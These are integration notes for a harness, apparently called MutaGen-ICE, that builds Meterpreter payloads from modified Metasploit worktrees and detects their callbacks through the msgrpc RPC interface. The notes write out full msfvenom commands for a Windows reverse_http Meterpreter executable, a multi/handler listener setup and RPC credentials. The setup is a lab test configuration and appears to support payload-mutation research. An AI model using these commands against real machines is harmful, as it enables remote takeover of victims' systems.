# Metasploit integration notes

Tested against metasploit-framework `6.5.16-dev-6b9b599a52` with Ruby 3.4.13
(rbenv, pinned by the repo's `.ruby-version`).

## Payload generation

MutaGen-ICE runs the candidate worktree's own `msfvenom` directly:

```text
<ruby> <worktree>/msfvenom -p windows/x64/meterpreter/reverse_http \
  LHOST=192.168.88.13 LPORT=8888 -f exe -o <worktree>/tmp/msf_http_8888.exe
```

with `BUNDLE_GEMFILE=<worktree>/Gemfile` and the pinned Ruby's `bin/` prepended
to `PATH`. `msfvenom` adds the worktree's `lib/` to `$LOAD_PATH`, so candidate
edits to modules such as `lib/msf/core/payload/windows/x64/reverse_http_x64.rb`
or the loader/payload modules change the generated executable. No C toolchain
is involved for the shared framework payload; the native Meterpreter binaries
come from the `metasploit-payloads` gem, with overrides searched first in
`~/.msf4/payloads/meterpreter/` and the framework's `data/meterpreter/`.

For the staged payload `windows/x64/meterpreter/reverse_http`, the generated
exe is only the HTTP stager (~7.7 KB PE, ~700-900 bytes payload). When it runs,
it phones home to the handler, which responds with the Meterpreter stage DLL
from the *handler's* framework. Use the stageless
`windows/x64/meterpreter_reverse_http` payload (or update the handler's
`data/meterpreter` binaries) if candidate edits to the stage/loader need to be
served by an unmodified running handler.

## Callback detection: msgrpc MessagePack RPC

The running `msfconsole` with `exploit/multi/handler` hosts the sessions. Load
the in-console RPC plugin so the callback plugin can query the same framework
instance:

```text
load msgrpc User=msf Pass=mutagen ServerHost=127.0.0.1 ServerPort=55552
```

`plugin/msgrpc.rb` starts the framework's `Msf::RPC::Service` HTTP server
(default `http://127.0.0.1:55552/api/`) with `binary/message-pack` POST bodies.
Each request is a MessagePack array:

```text
["auth.login", "<user>", "<pass>"]
  -> {"result" => "success", "token" => "TEMP..."}

["session.list", "<token>"]
  -> { 1 => {"type" => "meterpreter", "tunnel_local" => "...",
             "tunnel_peer" => "...", "via_exploit" => "...",
             "via_payload" => "...", "desc" => "Meterpreter",
             "info" => "USER @ HOST", "workspace" => "",
             "session_host" => "...", "session_port" => 53381,
             "target_host" => "", "username" => "...",
             "uuid" => "1izkzg0k", "exploit_uuid" => "...",
             "routes" => "", "arch" => "x64", "platform" => "windows"} }
```

Errors are returned as a MessagePack map with `"error" => true`,
`"error_message"`/`"error_string"`, `"error_code"`, and `"error_backtrace"`.
Tokens expire after a few minutes of inactivity; the plugin logs in lazily and
re-authenticates once if `session.list` reports an invalid token.

`sid_pool` in `lib/msf/core/session_manager.rb` increments monotonically and
never reuses IDs within a framework process, so the plugin uses the session ID
as the unique callback `id` for snapshot/wait detection. The payload UUID is
reported separately as `uuid`.

`msgrpc` uses plain HTTP and no SSL by default (unlike standalone `msfrpcd`,
which defaults to HTTPS on port 55553). The config explicitly sets
`ssl: false`, `port: 55552`.

## Server setup (proven test configuration)

In `~/repos/metasploit-framework`:

```text
./msfvenom -p windows/x64/meterpreter/reverse_http \
  LHOST=192.168.88.13 LPORT=8888 -f exe -o tmp/msf_http_8888.exe

./msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_http
set LHOST 0.0.0.0
set LPORT 8888
set ExitOnSession false
run -j
load msgrpc User=msf Pass=mutagen ServerHost=127.0.0.1 ServerPort=55552
```

The handler listens on `0.0.0.0:8888`; the callback RPC listener is
`127.0.0.1:55552`. Without a database connected Metasploit warns about payload
UUID tracking, but sessions still open and appear in `session.list`.

## Stdlib MessagePack

`msgpack_codec.py` implements the subset of MessagePack needed for `msgrpc`
RPC: positive/negative fixint, uint8/16/32/64, int8/16/32/64, float32/64, nil,
booleans, fixstr/str8/16/32, bin8/16/32, fixarray/array16/32, fixmap/map16/32.
No third-party Python packages are required.
